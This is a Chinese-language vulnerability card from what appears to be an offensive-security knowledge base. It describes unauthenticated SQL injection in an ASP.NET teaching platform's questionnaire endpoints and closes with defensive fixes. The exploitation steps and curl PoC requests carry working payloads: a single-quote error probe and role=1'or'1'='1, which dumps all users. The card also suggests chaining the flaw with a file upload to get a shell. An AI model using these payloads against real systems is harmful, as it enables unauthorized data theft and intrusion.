---
id: web-generic-sqli-dotnet-questionnaire-role-id-concat
title: 教学平台问卷接口 role/id/QuesId 直接 string.Concat 拼进 SQL：报错页回显表名列名，role=1'or'1'='1 一次拉取全部用户列表
type: scenario
domain: web
path: web/generic/sqli
technique: dotnet-mvc-string-concat-questionnaire-sqli
aliases:
- QuestionnaireAnswerUser SQL注入
- QnaireQuesResultUser SQL注入
- 教学平台 问卷接口 注入
- ASP.NET string.Concat SQL 拼接
- role 参数 注入
tags:
- web
- dotnet
- aspnet
- mvc
- sqli
- error-based
- string-concat
- unauthenticated
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V708
  verified_at: '2026-11-13T22:32:32+08:00'
  notes: 已对照原文及截图核对；拼接代码、单引号 500 报错回显（UserTypeCode 上下文）、role=1'or'1'='1 返回含管理员/超管的全量用户 JSON、QnaireQuesResultUser 第二入口报错均与原文一致；未进一步验证 union/堆叠查询
---

## 一句话结论

某 .NET 教学平台的 `/common/QuestionnaireAnswerUser`（参数 `role`、`id`）与 `/common/QnaireQuesResultUser`（参数 `role`、`QuesId`、`QuesOptionId`）把用户输入用 `string.Concat` 直接拼进 `select ...` 语句后交给 `GetList<T>` 执行，无参数化；实测单引号触发 500 报错页回显 SQL 片段与 `UserTypeCode='` 上下文，`role=1'or'1'='1` 即返回包含“管理员/超管”在内的全量用户 JSON。

## 原理

- **拼接方式**：`QuestionnaireAnswerUser` 中
  `text = string.Concat(new string[]{ "select TrueName,UserCount from (select TrueName,(select COUNT(*) from R_UserQnaireAnswer b where b.UserId=S_User.Id and b.QuestionnaireId=", id, ") as UserCount from S_User where UserTypeCode='", role, "') a where 1=1 " });`
  `id` 直接落在数字上下文，`role` 落在单引号字符串上下文；随后 `bll.GetList<AnswerUserModel>(text).ToList()` 执行。`radio` 只追加固定片段，不影响注入。
- **第二个入口**：`QnaireQuesResultUser` 中 `QuesId`、`QuesOptionId` 在数字上下文、`role` 在 `b.UserTypeCode='...'` 字符串上下文直接拼接，然后 `GetList<QuesResultUser>(sql)`。
- **为什么成立**：`GetList` 接收的是整条 SQL 文本（类 ORM 的字符串直通接口），没有参数占位符；应用侧也没有对 `role/id` 做类型转换（对比 `int.Parse` 才算天然安全）或白名单，单引号可闭合字符串，`or '1'='1` 可改写 WHERE 语义。
- **报错回显**：ASP.NET 未关闭详细错误页，SQL Server 的 `System.Data.SqlClient` 异常（“附近有语法错误。字符串 '...' 后的引号不完整”）被渲染进 500 页面，直接泄露表名（`S_User`、`R_UserQnaireAnswer`）、列名（`UserTypeCode`、`QuestionnaireId`）与 SQL 结构，形成报错注入 oracle。
- **匿名可达**：两个接口位于 `/common/` 路径、直接返回 JSON（`JsonRequestBehavior.AllowGet`），原文请求均未携带有效 Cookie 即触发。

## 触发条件

- ASP.NET MVC 应用存在把请求参数 `string.Concat`/`string.Format` 进 SQL 文本并交给 `GetList/ExecuteSql` 的接口。
- 注入点匿名或低权限可达。
- 数据库为 SQL Server（原文报错为 SQL Server 语法错误），返回详细错误页更佳。

## 利用步骤

1. 枚举 `/common/` 等公共 Controller 中接收字符串参数并拼 SQL 的动作。
2. 在数字型参数（`id`、`QuesId`）后加 `'` 或 `and 1=1` 观察 500/差异；在字符串型参数（`role`）中用 `'` 闭合。
3. 报错页读取表名/列名，构造布尔或联合查询。
4. 用 `role=1'or'1'='1` 类 payload 扩大结果集，直接拉取用户表；进一步可 `union select` 或堆叠（若驱动允许）读取其他表。

## PoC

```bash
# 1) 报错注入：单引号闭合 id，500 页回显 SQL 片段
curl -i "http://target/common/QuestionnaireAnswerUser?role=1&id=1'&radio="
# 页面回显：... as UserCount ... from S_User where UserTypeCode='附近有语法错误。字符串 ')' a where 1=1 ' 后的引号不完整。

# 2) 布尔改写：返回全量用户 JSON（原文实测含“管理员”“超管”等 TrueName）
curl "http://target/common/QuestionnaireAnswerUser?role=1'or'1'='1&id=1&radio="

# 3) 第二入口：QuesOptionId 单引号触发报错
curl -i "http://target/common/QnaireQuesResultUser?role=1&QuesId=1&QuesOptionId=1'"
# 回显：... and b.UserTypeCode='附近有语法错误。字符串 '' 后的引号不完整。
```

## 变体与关联

- **同系统 Banner 写入**：`BannerModel.Add` 中 `string.Format("Insert into S_Banner values('{0}','{1}',(Select Count(*)+1 From S_Banner),'{2}')", model.Href, text, model.Title)` 后 `ExecuteSql`，是同一“字符串拼 SQL”家族的二次注入 sink；原文未验证该动作鉴权与可达性，仅作线索记录，不能当作已打通链路。
- **同系统上传/下载**：本平台同时存在未鉴权 aspx 上传与 `/bin` 程序集下载，可与注入组合完成“注入拖库 + 上传 GetShell”多条链。
- 与库内 .NET 审计卡 `code-analysis-source-audit-dotnet-mvc-ilspy-route-search` 的 sink 搜索思路一致：反编译后全局搜 `select/where/Insert into` 再回溯参数来源。

## 检测与防御

- 所有 SQL 改为参数化查询（`SqlParameter`/EF LINQ），禁止 `string.Concat`/`string.Format` 拼接用户输入。
- `id/QuesId/QuesOptionId` 等数字参数强制 `int.Parse`/类型化模型绑定，`role` 用枚举白名单。
- 关闭详细错误页（`customErrors mode="On"`、`httpErrors errorMode="Custom"`），避免 SQL 报错回显。
- WAF/日志监控对 `role`、`id` 参数中的单引号、`or '1'='1`、`union select` 特征告警。
